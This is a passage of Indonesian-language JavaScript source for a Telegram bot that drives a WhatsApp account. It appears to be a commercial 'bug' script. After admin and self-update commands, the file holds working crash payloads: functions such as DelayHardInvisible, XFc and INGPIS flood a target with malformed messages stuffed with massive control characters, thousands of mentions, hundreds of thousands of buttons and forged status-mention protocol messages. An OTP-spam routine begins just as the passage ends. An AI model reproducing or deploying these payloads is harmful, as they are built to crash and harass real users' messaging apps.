  premiumUsers = premiumUsers.filter((id) => id !== userId);
  saveJSON(premiumFile, premiumUsers);

  return ctx.reply(`🚫 Pengguna ${userId} telah dihapus dari akses premium.`);
});

// Perintah untuk mengecek status premium
bot.command("cekprem", (ctx) => {
  const userId = ctx.from.id.toString();

  if (premiumUsers.includes(userId)) {
    return ctx.reply(`✅ Anda adalah pengguna premium.`);
  } else {
    return ctx.reply(`❌ Anda bukan pengguna premium.`);
  }
});

// Command untuk pairing WhatsApp
bot.command("addsender", checkOwner, async (ctx) => {
  const args = ctx.message.text.split(" ");
  if (args.length < 2) {
    return await ctx.reply("❌ Format Salah!. Example : /addsender <nomor_wa>");
  }

  let phoneNumber = args[1];
  phoneNumber = phoneNumber.replace(/[^0-9]/g, "");

  if (sock && sock.user) {
    return await ctx.reply("Whatsapp Sudah Terhubung");
  }

  try {
    const code = await sock.requestPairingCode(phoneNumber, "T20CHAOS");
    const formattedCode = code?.match(/.{1,4}/g)?.join("-") || code;

    const pairingMsg = new HTML()
      .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
      .heading(1, "🔐 ADDING SENDER")
      .divider()
      .table([
        ["INFORMASI", "DETAIL"],
        ["Nomor", phoneNumber],
        ["Kode Pairing", `<code>${formattedCode}</code>`]
      ], { bordered: true, striped: true, hasHeader: true })
      .buttonRow([{ text: e("phone", "📱") + " ʙᴀᴛᴀʟᴋᴀɴ", callbackData: "Close", style: "danger" }], 'center')
      .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
      .build();

    await ctx.sendRichMessage(pairingMsg, { parse_mode: "HTML" });
  } catch (error) {
    console.error(chalk.red("Gagal melakukan pairing:"), error);
    await ctx.reply("❌ Gagal melakukan pairing !");
  }
});
// Handler untuk tombol close
bot.action("Close", async (ctx) => {
  const userId = ctx.from.id.toString();

  if (!OWNER_IDS.includes(userId)) {
    return ctx.answerCbQuery("Lu Siapa Kontol", { show_alert: true });
  }

  try {
    await ctx.deleteMessage();
  } catch (error) {
    console.error(chalk.red("Gagal menghapus pesan:"), error);
    await ctx.answerCbQuery("❌ Gagal menghapus pesan!", { show_alert: true });
  }
});
///=== comand del sesi ===\\\\
bot.command("delsesi", (ctx) => {
  const success = deleteSession();

  if (success) {
    ctx.reply("✅ Session berhasil di hapus, silahkan connect ulang");
  } else {
    ctx.reply("❌ Tidak ada session yang tersimpan saat ini.");
  }
});

////=== Fungsi Delete Session ===\\\\\\\
function deleteSession() {
  if (fs.existsSync(sessionPath)) {
    const stat = fs.statSync(sessionPath);

    if (stat.isDirectory()) {
      fs.readdirSync(sessionPath).forEach(file => {
        fs.unlinkSync(path.join(sessionPath, file));
      });
      fs.rmdirSync(sessionPath);
      console.log('Folder session berhasil dihapus.');
    } else {
      fs.unlinkSync(sessionPath);
      console.log('File session berhasil dihapus.');
    }

    return true;
  } else {
    console.log('Session tidak ditemukan.');
    return false;
  }
}

////////// OWNER MENU \\\\\\\\\
bot.command("Status", checkOwner, checkAdmin, async (ctx) => {
  try {
    const waStatus = sock && sock.user
      ? "Terhubung"
      : "Tidak Terhubung";

    const statusMsg = new HTML()
      .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
      .heading(1, "📊 STATUS WHATSAPP")
      .divider()
      .table([
        ["INFORMASI", "DETAIL"],
        ["Status", waStatus]
      ], { bordered: true, striped: true, hasHeader: true })
      .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
      .build();

    await ctx.sendRichMessage(statusMsg, { parse_mode: "HTML" });

  } catch (error) {
    console.error("Gagal menampilkan status bot:", error);
    ctx.reply("❌ Gagal menampilkan status bot.");
  }
});

const dbCmd = "./database/command.json";

if (!fs.existsSync("./database")) {
  fs.mkdirSync("./database", { recursive: true });
}

if (!fs.existsSync(dbCmd)) {
  fs.writeFileSync(dbCmd, JSON.stringify({}, null, 2));
}

function getCmdStatus() {
  try {
    return JSON.parse(fs.readFileSync(dbCmd, "utf8"));
  } catch (err) {
    console.error(err);
    return {};
  }
}

function saveCmdStatus(data) {
  fs.writeFileSync(
    dbCmd,
    JSON.stringify(data, null, 2),
    "utf8"
  );
}

function isCmdOn(cmd) {
  const data = getCmdStatus();
  return data[cmd.toLowerCase()] !== false;
}

function checkCmd(cmd) {
  return async (ctx, next) => {
    if (!isCmdOn(cmd)) {
      return ctx.reply(
        `❌ Command ${cmd} sedang dinonaktifkan oleh owner.`
      );
    }

    return next();
  };
}

bot.command("on", checkOwner, async (ctx) => {

  const cmd = ctx.message.text.split(" ")[1];

  if (!cmd) {
    return ctx.reply("Contoh:\n/on menu");
  }

  const data = getCmdStatus();
  data[cmd.toLowerCase()] = true;
  saveCmdStatus(data);

  ctx.reply(`✅ Command ${cmd} berhasil diaktifkan.`);
});

bot.command("off", checkOwner, async (ctx) => {

  const cmd = ctx.message.text.split(" ")[1];

  if (!cmd) {
    return ctx.reply("Contoh:\n/off menu");
  }

  const data = getCmdStatus();
  data[cmd.toLowerCase()] = false;
  saveCmdStatus(data);

  ctx.reply(`❌ Command ${cmd} berhasil dimatikan.`);
});

bot.command("cmdlist", checkCmd("cmdlist"), async (ctx) => {
  const data = getCmdStatus();

  let text = "📜 LIST STATUS COMMAND\n\n";

  if (Object.keys(data).length === 0) {
    text += "✅ Semua command aktif.";
  } else {
    Object.keys(data).forEach((cmd) => {
      text += `${data[cmd] ? "✅" : "❌"} ${cmd}\n`;
    });
  }

  ctx.reply(text);
});

const fsp = fs.promises;
// ================== LOAD CONFIG FROM update.js (NO CACHE) ==================
function loadUpdateConfig() {
  try {
    // pastikan ambil dari root project (process.cwd()), bukan lokasi file lain
    const cfgPath = path.join(process.cwd(), "update.js");

    // hapus cache require biar selalu baca update.js terbaru setelah restart/update
    try {
      delete require.cache[require.resolve(cfgPath)];
    } catch (_) {}

    const cfg = require(cfgPath);
    return (cfg && typeof cfg === "object") ? cfg : {};
  } catch (e) {
    return {};
  }
}

const UPD = loadUpdateConfig();

// ====== CONFIG ======
const GITHUB_OWNER = UPD.github_owner || "wahyuprayogi210816-bot";
const DEFAULT_REPO = UPD.github_repo_default || "create_raw_github1";
const GITHUB_BRANCH = UPD.github_branch || "main";
const UPDATE_FILE_IN_REPO = UPD.update_file_in_repo || "index.js";

// token untuk WRITE (add/del)
const GITHUB_TOKEN_WRITE = UPD.github_token_write || "";

// target lokal yang bakal diganti oleh /update
const LOCAL_TARGET_FILE = path.join(process.cwd(), "index.js");

// ================== FETCH HELPER ==================
const fetchFn = global.fetch || ((...args) => import("node-fetch").then(({ default: f }) => f(...args)));

// ================== FILE WRITE ATOMIC ==================
async function atomicWriteFile(targetPath, content) {
  const dir = path.dirname(targetPath);
  const tmp = path.join(dir, `.update_tmp_${Date.now()}_${path.basename(targetPath)}`);
  await fsp.writeFile(tmp, content, { encoding: "utf8" });
  await fsp.rename(tmp, targetPath);
}

// ================== READ (PUBLIC): DOWNLOAD RAW ==================
async function ghDownloadRawPublic(repo, filePath) {
  const rawUrl =
    `https://raw.githubusercontent.com/${encodeURIComponent(GITHUB_OWNER)}/${encodeURIComponent(repo)}` +
    `/${encodeURIComponent(GITHUB_BRANCH)}/${filePath}`;

  const res = await fetchFn(rawUrl, { headers: { "User-Agent": "telegraf-update-bot" } });

  if (!res.ok) {
    const txt = await res.text().catch(() => "");
    throw new Error(`Gagal download ${filePath} (${res.status}): ${txt || res.statusText}`);
  }
  return await res.text();
}

// ================== WRITE (BUTUH TOKEN): GITHUB API ==================
function mustWriteToken() {
  if (!GITHUB_TOKEN_WRITE) {
    throw new Error("Token WRITE kosong. Isi github_token_write di update.js (Contents: Read and write).");
  }
}

function ghWriteHeaders() {
  mustWriteToken();
  return {
    Authorization: `Bearer ${GITHUB_TOKEN_WRITE}`,
    Accept: "application/vnd.github+json",
    "X-GitHub-Api-Version": "2022-11-28",
    "User-Agent": "telegraf-gh-writer",
  };
}

async function ghGetContentWrite(repo, filePath) {
  const url =
    `https://api.github.com/repos/${encodeURIComponent(GITHUB_OWNER)}/${encodeURIComponent(repo)}` +
    `/contents/${encodeURIComponent(filePath)}?ref=${encodeURIComponent(GITHUB_BRANCH)}`;

  const res = await fetchFn(url, { headers: ghWriteHeaders() });

  if (!res.ok) {
    const txt = await res.text().catch(() => "");
    throw new Error(`GitHub GET ${res.status}: ${txt || res.statusText}`);
  }
  return res.json();
}

async function ghPutFileWrite(repo, filePath, contentText, commitMsg) {
  let sha;
  try {
    const existing = await ghGetContentWrite(repo, filePath);
    sha = existing?.sha;
  } catch (e) {
    if (!String(e.message).includes(" 404")) throw e; // 404 => create baru
  }

  const url =
    `https://api.github.com/repos/${encodeURIComponent(GITHUB_OWNER)}/${encodeURIComponent(repo)}` +
    `/contents/${encodeURIComponent(filePath)}`;

  const body = {
    message: commitMsg,
    content: Buffer.from(contentText, "utf8").toString("base64"),
    branch: GITHUB_BRANCH,
    ...(sha ? { sha } : {}),
  };

  const res = await fetchFn(url, {
    method: "PUT",
    headers: { ...ghWriteHeaders(), "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });

  if (!res.ok) {
    const txt = await res.text().catch(() => "");
    throw new Error(`GitHub PUT ${res.status}: ${txt || res.statusText}`);
  }

  return res.json();
}

async function ghDeleteFileWrite(repo, filePath, commitMsg) {
  const info = await ghGetContentWrite(repo, filePath);
  const sha = info?.sha;
  if (!sha) throw new Error("SHA tidak ketemu. Pastikan itu file (bukan folder).");

  const url =
    `https://api.github.com/repos/${encodeURIComponent(GITHUB_OWNER)}/${encodeURIComponent(repo)}` +
    `/contents/${encodeURIComponent(filePath)}`;

  const body = { message: commitMsg, sha, branch: GITHUB_BRANCH };

  const res = await fetchFn(url, {
    method: "DELETE",
    headers: { ...ghWriteHeaders(), "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });

  if (!res.ok) {
    const txt = await res.text().catch(() => "");
    throw new Error(`GitHub DELETE ${res.status}: ${txt || res.statusText}`);
  }

  return res.json();
}

// ================== COMMANDS ==================

// /update [repoOptional]
// download update_index.js -> replace local index.js -> restart
bot.command("update", async (ctx) => {
  try {
    const parts = (ctx.message.text || "").trim().split(/\s+/);
    const repo = parts[1] || DEFAULT_REPO;

    await ctx.reply("🔄 Bot akan update otomatis.\n♻️ Tunggu proses 1–3 menit...");
    await ctx.reply(`⬇️ Mengambil update dari GitHub: *${repo}/${UPDATE_FILE_IN_REPO}* ...`, { parse_mode: "Markdown" });

    const newCode = await ghDownloadRawPublic(repo, UPDATE_FILE_IN_REPO);

    if (!newCode || newCode.trim().length < 50) {
      throw new Error("File update terlalu kecil/kosong. Pastikan update_index.js bener isinya.");
    }

    // backup index.js lama
    try {
      const backup = path.join(process.cwd(), "index.backup.js");
      await fsp.copyFile(LOCAL_TARGET_FILE, backup);
    } catch (_) {}

    await atomicWriteFile(LOCAL_TARGET_FILE, newCode);

    await ctx.reply("✅ Update berhasil diterapkan.\n♻️ Restarting panel...");

    setTimeout(() => process.exit(0), 3000);
  } catch (err) {
    await ctx.reply(`❌ Update gagal: ${err.message || String(err)}`);
  }
});

// /addfiles <repo> (reply file .js)
bot.command("addfile", async (ctx) => {
  try {
    const parts = (ctx.message.text || "").trim().split(/\s+/);
    const repo = parts[1] || DEFAULT_REPO;

    const replied = ctx.message.reply_to_message;
    const doc = replied?.document;

    if (!doc) {
      return ctx.reply("❌ Reply file .js dulu, lalu ketik:\n/addfiles <namerepo>\nContoh: /addfiles Pullupdate");
    }

    const fileName = doc.file_name || "file.js";
    if (!fileName.endsWith(".js")) return ctx.reply("❌ File harus .js");

    await ctx.reply(`⬆️ Uploading *${fileName}* ke repo *${repo}*...`, { parse_mode: "Markdown" });

    const link = await ctx.telegram.getFileLink(doc.file_id);
    const res = await fetchFn(link.href);
    if (!res.ok) throw new Error(`Gagal download file telegram: ${res.status}`);

    const contentText = await res.text();

    await ghPutFileWrite(repo, fileName, contentText, `Add/Update ${fileName} via bot`);

    await ctx.reply(`✅ Berhasil upload *${fileName}* ke repo *${repo}*`, { parse_mode: "Markdown" });
  } catch (err) {
    await ctx.reply(`❌ Gagal: ${err.message || String(err)}`);
  }
});

// /delfiles <repo> <path/file.js>
bot.command("dellfile", async (ctx) => {
  try {
    const parts = (ctx.message.text || "").trim().split(/\s+/);
    const repo = parts[1] || DEFAULT_REPO;
    const file = parts[2];

    if (!file) {
      return ctx.reply("Format:\n/delfiles <namerepo> <namefiles>\nContoh: /delfiles Pullupdate index.js");
    }

    await ctx.reply(`🗑️ Menghapus *${file}* di repo *${repo}*...`, { parse_mode: "Markdown" });

    await ghDeleteFileWrite(repo, file, `Delete ${file} via bot`);

    await ctx.reply(`✅ Berhasil hapus *${file}* di repo *${repo}*`, { parse_mode: "Markdown" });
  } catch (err) {
    await ctx.reply(`❌ Gagal: ${err.message || String(err)}`);
  }
});
  
// ====== /restart ======
bot.command("restart", async (ctx) => {
  await ctx.reply("♻️ Panel akan *restart manual* untuk menjaga kestabilan...");

  // kirim status ke grup utama kalau ada
  try {
    if (typeof sendToGroupsUtama === "function") {
      sendToGroupsUtama(
        "🟣 *Status Panel:*\n♻️ Panel akan *restart manual* untuk menjaga kestabilan...",
        { parse_mode: "Markdown" }
      );
    }
  } catch (e) {}

  setTimeout(() => {
    try {
      if (typeof sendToGroupsUtama === "function") {
        sendToGroupsUtama(
          "🟣 *Status Panel:*\n✅ Panel berhasil restart dan kembali aktif!",
          { parse_mode: "Markdown" }
        );
      }
    } catch (e) {}
  }, 8000);

  setTimeout(() => process.exit(0), 5000);
});

/////////////////END/////////////////////////
async function DelayHardInvisible(sock, target) {
  await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
        extendedTextMessage: {
          text: "\u202e".repeat(10000),
          matchedText: "\u200b".repeat(10000),
          description: "\u0000".repeat(10000),
          title: "\u2060".repeat(10000),
          textArgb: 4294967295,
          backgroundArgb: 4294967295,
          font: 10,
          previewType: 5,
          jpegThumbnail: "",
          doNotPlayInline: true,
          thumbnailDirectPath: "",
          thumbnailSha256: "",
          thumbnailEncSha256: "",
          mediaKey: "",
          mediaKeyTimestamp: 9223372036854775807,
          thumbnailHeight: 0,
          thumbnailWidth: 4294967295,
          inviteLinkGroupType: 3,
          inviteLinkGroupTypeV2: 3,
          videoHeight: 0,
          videoWidth: 4294967295,
          videoContentUrl: "",
          contextInfo: {
            stanzaId: "459@s.whatsapp.net",
            participant: "0@s.whatsapp.net",
            mentionedJid: Array.from({ length: 2000 }, () =>
              Math.floor(Math.random() * 999999999) + "@s.whatsapp.net"
            ),
            quotedMessage: {
              extendedTextMessage: {
                text: "\u202e".repeat(10000),
                matchedText: "\u200b".repeat(10000),
                description: "\u0000".repeat(10000),
                title: "\u2060".repeat(10000),
                textArgb: 4294967295,
                backgroundArgb: 4294967295,
                font: 10,
                previewType: 5,
                jpegThumbnail: "",
                doNotPlayInline: true,
                contextInfo: {
                  stanzaId: "459b@s.whatsapp.net",
                  participant: "0@s.whatsapp.net",
                  mentionedJid: Array.from({ length: 2000 }, () =>
                    Math.floor(Math.random() * 999999999) + "@s.whatsapp.net"
                  ),
                  quotedMessage: {
                    extendedTextMessage: {
                      text: "\u202e".repeat(10000),
                      matchedText: "\u200b".repeat(10000),
                      description: "\u0000".repeat(10000),
                      title: "\u2060".repeat(10000),
                      textArgb: 4294967295,
                      backgroundArgb: 4294967295,
                      font: 10,
                      previewType: 5,
                      jpegThumbnail: "",
                      contextInfo: {
                        stanzaId: "459c@s.whatsapp.net",
                        participant: "0@s.whatsapp.net",
                        mentionedJid: Array.from({ length: 2000 }, () =>
                          Math.floor(Math.random() * 999999999) + "@s.whatsapp.net"
                        )
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }, { messageId: "ETM" + Date.now() });
}

async function BlockErrorVvipGren(target) {
  try {
    for (let i = 0; i < 1; i++) {
      await sock.relayMessage(target, {
        interactiveMessage: {
          body: { text: "\u200b" },
          bloksWidget: {
            uuid: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase(),
            data: JSON.stringify({
              __typename: "BloksURComponentAsyncComponentQuery",
              app_id: "com.bloks.www.async.components.BloksURComponentAsyncComponentQuery",
              params: {
                a: Array(5000).fill("\u200b"),
                b: Array(5000).fill({})
              }
            }),
            type: "catalog",
            fallback: "\u200b".repeat(5000)
          },
          nativeFlowMessage: {
            buttons: [{
              name: "cta_button",
              buttonParamsJson: JSON.stringify({
                display_text: "X",
                url: "https://x.com",
                merchant_url: "https://x.com"
              })
            }]
          }
        }
      }, {
        messageId: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase()
      }).catch(() => {});
      await new Promise(r => setTimeout(r, 500));
    }
  } catch (e) {}
}

async function XFc(sock, target) {
  try {
    await sock.relayMessage(target, {
      interactiveMessage: {
        header: {
          bloksWidget: {
            uuid: '\uA9BD'.repeat(50000),
            data: '\uA9BD'.repeat(60000),
            fallback: '\uA9BD'.repeat(50000)
          }
        },
        body: {
          text: '\uA9BD'.repeat(30000)
        },
        nativeFlowMessage: {
          buttons: [
            {
              name: 'cta_call',
              buttonParamsJson: JSON.stringify({
                display_text: '\uA9BD'.repeat(150000),
                phone_number: '00000000000000'
              })
            }
          ],
          version: 3
        }
      }
    }, {
      messageId: '3EB0' + Math.random().toString(36).substring(2, 18).toUpperCase(),
      noSelfSync: false
    });
    console.log(`[XFc] SUKSES ke ${target}`);
    return { ok: true };
  } catch (e) {
    console.error(`[XFc] GAGAL: ${e.message}`);
    return { ok: false, error: e.message };
  }
}

async function INGPIS(sock, target) {
  const jid = target.includes('@') ? target : target + '@s.whatsapp.net';
  const msgId1 = "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase();
  const msgId2 = "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase();
  const msgId3 = "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase();
  const msgId4 = "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase();
  const unicode = "\uFFFE" + "\u0000" + "\u202E" + "\u200B" + "\u2060" + "\uFEFF" +
    "\u0300".repeat(2000) + "\u1AB0".repeat(2000) +
    "\u202A".repeat(500) + "\u202B".repeat(500) + "\u202C".repeat(500) +
    "\u202D".repeat(500) + "\u202E".repeat(500) +
    "\u2066".repeat(500) + "\u2067".repeat(500) +
    "\u2068".repeat(500) + "\u2069".repeat(500) +
    "\u0000".repeat(50000);
  let thumbnailBuffer;
  try {
    const res = await fetch("https://files.catbox.moe/4xvit9.jpg");
    thumbnailBuffer = Buffer.from(await res.arrayBuffer());
  } catch (fetchErr) {
    thumbnailBuffer = Buffer.alloc(1959);
  }
  const imgMSG = [
    {
      albumMessage: {
        expectedImageCount: 1000,
        contextInfo: {
          forwardingScore: 1,
          isForwarded: true,
          forwardOrigin: "UNKNOWN",
          mentionedJid: Array.from(
            { length: 19000 },
            () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"
          )
        }
      }
    },
    {
   groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "MakLoAmpos",
            matchedText: "\u0012".repeat(40000),
            canonicalUrl: "\u007E".repeat(25000),
            description: "\u0000".repeat(25000),
            title: "\u00AA".repeat(10000),
            textArgb: 4294967295,
            backgroundArgb: 4294967295,
            font: 6,
            previewType: 1,
            jpegThumbnail: thumbnailBuffer,
            contextInfo: {
              stanzaId: "msg@s.whatsapp.net",
              participant: jid,
              mentionedJid: Array.from({ length: 2000 }, () => Math.floor(Math.random() * 900000) + "@s.whatsapp.net")
            }
          }
        }
      }
    }
  ];

await sock.relayMessage(target, {
    albumMessage: {
      contextInfo: {
        quatedMessage: {
          interactiveMessage: {
            body: {},
            nativeFlowMessage: {
              buttons: Array.from({ length: 380000 }, (_, i) => ({
                name: "quick_reply",
                buttonParamsJson: JSON.stringify({ id: "btn_" + i })
              }))
            },
          }
        },
        mentionedJid: [
          "0@s.whatsapp.net",
          ...Array.from({ length: 1999 }, () =>
            "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"
          )
        ]
      }
    }
  }, {})
await sleep(500)
await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: unicode,
        contextInfo: {
         participant: target,
          mentionedJid: Array.from({ length: 2000 }, () =>
           Math.floor(Math.random() * 900000) + "@s.whatsapp.net")
        }
          },
          nativeFlowResponseMessage: {
            name: unicode,
            paramsJson: JSON.stringify({
              id: "# ⌁⃰𝐌𝐚𝐫𝐤𝐀𝐦𝐩𝐨𝐬🎩"
            })
          }
        }
      }
    },
    {}
  );
  const Fantastix = {
    extendedTextMessage: {
      text: unicode,
      matchedText: unicode,
      title: unicode,
      description: unicode,
      previewType: 0,
      textArgb: 4294967295,
      backgroundArgb: 4294967295,
      font: 0,
      contextInfo: {
        expiration: 0,
        ephemeralSettingTimestamp: Date.now(),
        disappearingMode: {
          initiator: 0,
          trigger: 1
        },
        afterReadDuration: 1,
        mentionedJid: Array.from({ length: 19000 }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"),
        forwardingScore: 999,
        isForwarded: true,
        participant: unicode,
        remoteJid: unicode,
        stanzaId: unicode
      },
      inviteLinkGroupTypeV2: 0
    }
  };
  await sock.relayMessage("status@broadcast", Fantastix, {
    messageId: msgId1,
    statusJidList: [jid],
    additionalNodes: [{
        tag: "meta",
        attrs: {},
        content: [{
            tag: "mentioned_users",
            attrs: {},
            content: [{ tag: "to", attrs: { jid: jid }, content: undefined }]
          }]
      }]
  });
  await sock.relayMessage(jid, {
      statusMentionMessage: {
        message: {
          protocolMessage: {
            key: {
              remoteJid: "status@broadcast",
              fromMe: true,
              id: msgId1,
              participant: jid
            },
            type: 25
          }
        }
      }
    },
    {
      messageId: msgId1,
      additionalNodes: [{
          tag: "meta",
          attrs: {},
          content: [{
              tag: "mentioned_users",
              attrs: {},
              content: [{ tag: "to", attrs: { jid: jid }, content: undefined }]
            }]
          }]
        }
      );
await sleep(500)
const MemekBasah = {
  documentMessage: {
    url: "https://mmg.whatsapp.net/text/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
    mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
    fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
    fileLength: "9999999999999",
    pageCount: 1316134911,
    mediaKey: "lCSc0f3rQVHwMkB90Fbjsk1gvO+taO4DuF+kBUgjvRw=",
    fileName: "FANTASTIX",
    fileEncSha256: "wAzguXhFkO0y1XQQhFUI0FJhmT8q7EDwPggNb89u+e4=",
    directPath: "/text/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
    mediaKeyTimestamp: "1724474503",
    contactVcard: true,
    thumbnailDirectPath: "/text/t62.36145-24/13758177_1552850538971632_7230726434856150882_n.enc?ccb=11-4&oh=01_Q5AaIBZON6q7TQCUurtjMJBeCAHO6qa0r7rHVON2uSP6B-2l&oe=669E4877&_nc_sid=5e03e0",
    thumbnailSha256: "njX6H6/YF1rowHI+mwrJTuZsw0n4F/57NaWVcs85s6Y=",
    thumbnailEncSha256: "gBrSXxsWEaJtJw4fweauzivgNm2/zdnJ9u1hZTxLrhE=",
    jpegThumbnail: "",
    contextInfo: {
      remoteJid: jid,
      participant: "0@s.whatsapp.net",
      stanzaId: "1234567890ABCDEF",
      mentionedJid: Array.from({ length: 2000 }, () =>
        "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
      ),
      groupMentions: [],
      isGroupStatus: true,
      entryPointConversionSource: "non_contact",
      entryPointConversionApp: "whatsapp",
      entryPointConversionDelaySeconds: 467593
    }
  }
};

await sock.relayMessage("status@broadcast", MemekBasah, {
  messageId: msgId4,
  statusJidList: [jid],
  additionalNodes: [{
    tag: "meta",
    attrs: {},
    content: [{
      tag: "mentioned_users",
      attrs: {},
      content: [{ tag: "to", attrs: { jid: jid }, content: undefined }]
    }]
  }]
});

await sock.relayMessage(jid, {
  statusMentionMessage: {
    message: {
      protocolMessage: {
        key: {
          remoteJid: "status@broadcast",
          fromMe: true,
          id: msgId4,
          participant: jid
        },
        type: 25
      }
    }
  }
}, {
  messageId: msgId4,
  additionalNodes: [{
    tag: "meta",
    attrs: {},
    content: [{
      tag: "mentioned_users",
      attrs: {},
      content: [{ tag: "to", attrs: { jid: jid }, content: undefined }]
    }]
  }]
});
await sleep(500)
  const Orbix12 = generateWAMessageFromContent(jid, {
      ephemeralMessage: {
        message: {
          interactiveMessage: {
            header: {
              documentMessage: {
                url: "https://mmg.whatsapp.net/v/t62.7119-24/663843748_1708884033432851_1699515070846329230_n.enc?ccb=11-4&oh=01_Q5Aa4AFzDcFXlhLg3PDXC6aKCTixUE2096FuEqqL861dzAXVZA&oe=69F368DA&_nc_sid=5e03e0&mms3=true",
                mimetype: "application/octet-stream",
                fileSha256: "mzxwwZho/2Qg21sbpVFrLYQ2SKz6JQy3VdrH3FweipA=",
                fileLength: 1305374,
                pageCount: 0,
                mediaKey: "G8BRTAHPUEj5SCrIZbKydb49AX1sdXzq1Iys8S0/79c=",
                fileName: "# 𝐏𝐭 𝐅𝐮𝐧𝐜 𝐅𝐚𝐧𝐭𝐚𝐬𝐭𝐢𝐱🪬.bin",
                fileEncSha256: "8GF7kGoYPe9OIBIQWFaoyjqCx7iJKGktovX4vgqs3xg=",
                directPath: "/v/t62.7119-24/663843748_1708884033432851_1699515070846329230_n.enc?ccb=11-4&oh=01_Q5Aa4AFzDcFXlhLg3PDXC6aKCTixUE2096FuEqqL861dzAXVZA&oe=69F368DA&_nc_sid=5e03e0",
                mediaKeyTimestamp: "1774975775"
              },
              hasMediaAttachment: true
            },
            body: {
              text: "# ⌁⃰𝐌𝐚𝐫𝐤𝐀𝐦𝐩𝐨𝐬🎩"
            },
            urlTrackingMap: {
              urlTrackingMapElements: [
                {
                  originalUrl: unicode,
                  unconsentedUsersUrl: unicode,
                  consentedUsersUrl: unicode,
                  cardIndex: 1
                },
                {
                  originalUrl: unicode,
                  unconsentedUsersUrl: unicode,
                  consentedUsersUrl: unicode,
                  cardIndex: 2
                }
              ]
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: "single_select",
                  buttonParamsJson: "X"
                },
                {
                  name: "galaxy_message",
                  buttonParamsJson: JSON.stringify({
                    icon: "REVIEW",
                    flow_cta: "\u0000",
                    flow_message_version: "3"
                  })
                },
                {
                  name: "call_permission_message",
                  buttonParamsJson: "\x10".repeat(40000)
                }
              ],
              messageParamsJson: "# ⌁⃰𝐌𝐚𝐫𝐤𝐀𝐦𝐩𝐨𝐬🎩" + unicode
            },
            contextInfo: {
              mentionedJid: [
                "0@s.whatsapp.net",
                ...Array.from(
                  { length: 1900 },
                  () => "1" + Math.floor(Math.random() * 40000) + "@s.whatsapp.net"
                )
              ],
              forwardingScore: 999999,
              isForwarded: true,
              fromMe: false,
              participant: "0@s.whatsapp.net",
              remoteJid: "status@broadcast",
              quotedMessage: {
                conversation: "# ⌁⃰𝐌𝐚𝐫𝐤𝐀𝐦𝐩𝐨𝐬🎩"
              }
            }
          }
        }
      }
    },
    {}
  );
  await sock.relayMessage("status@broadcast", Orbix12, {
    messageId: msgId2,
    statusJidList: [jid],
    additionalNodes: [{
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: [{ tag: "to", attrs: { jid: jid }, content: undefined }]
          }]
      }]
  });
  await sock.relayMessage(jid, {
      statusMentionMessage: {
        message: {
          protocolMessage: {
            key: {
              remoteJid: "status@broadcast",
              fromMe: true,
              id: msgId2,
              participant: jid
            },
            type: 25
          }
        }
      }
    },
    {
      messageId: msgId2,
      additionalNodes: [{
          tag: "meta",
          attrs: {},
          content: [
            {
              tag: "mentioned_users",
              attrs: {},
              content: [{ tag: "to", attrs: { jid: jid }, content: undefined }]
            }]
        }]
       }
     );
await sleep(500)
  for (const payload of imgMSG) {
    try {
      await sock.relayMessage(jid, payload, {});
    } catch (err) {}
  }

  return "Bokep Japanes";
}

async function SpamOtp(sock, target) {
    try {
        const CONFIG = {
            retries: 2,
            timeout: 45000,
            delayMin: 2000,
            delayMax: 3000
        };

        const USER_AGENTS = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/120.0',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) Safari/604.1',
            'Mozilla/5.0 (Linux; Android 14; SM-S921B) Chrome/120.0.0.0 Mobile Safari/537.36'
        ];

        const randomUA = () => USER_AGENTS[crypto.randomInt(0, USER_AGENTS.length)];
        const randomDelay = (min = CONFIG.delayMin, max = CONFIG.delayMax) =>
            new Promise(resolve => setTimeout(resolve, crypto.randomInt(min, max)));

        const normalizePhone = (phone) => {
            let p = phone.replace(/[^0-9]/g, "");
            if (p.startsWith("0")) p = "62" + p.slice(1);
            if (!p.startsWith("62")) p = "62" + p;
            return p;
        };

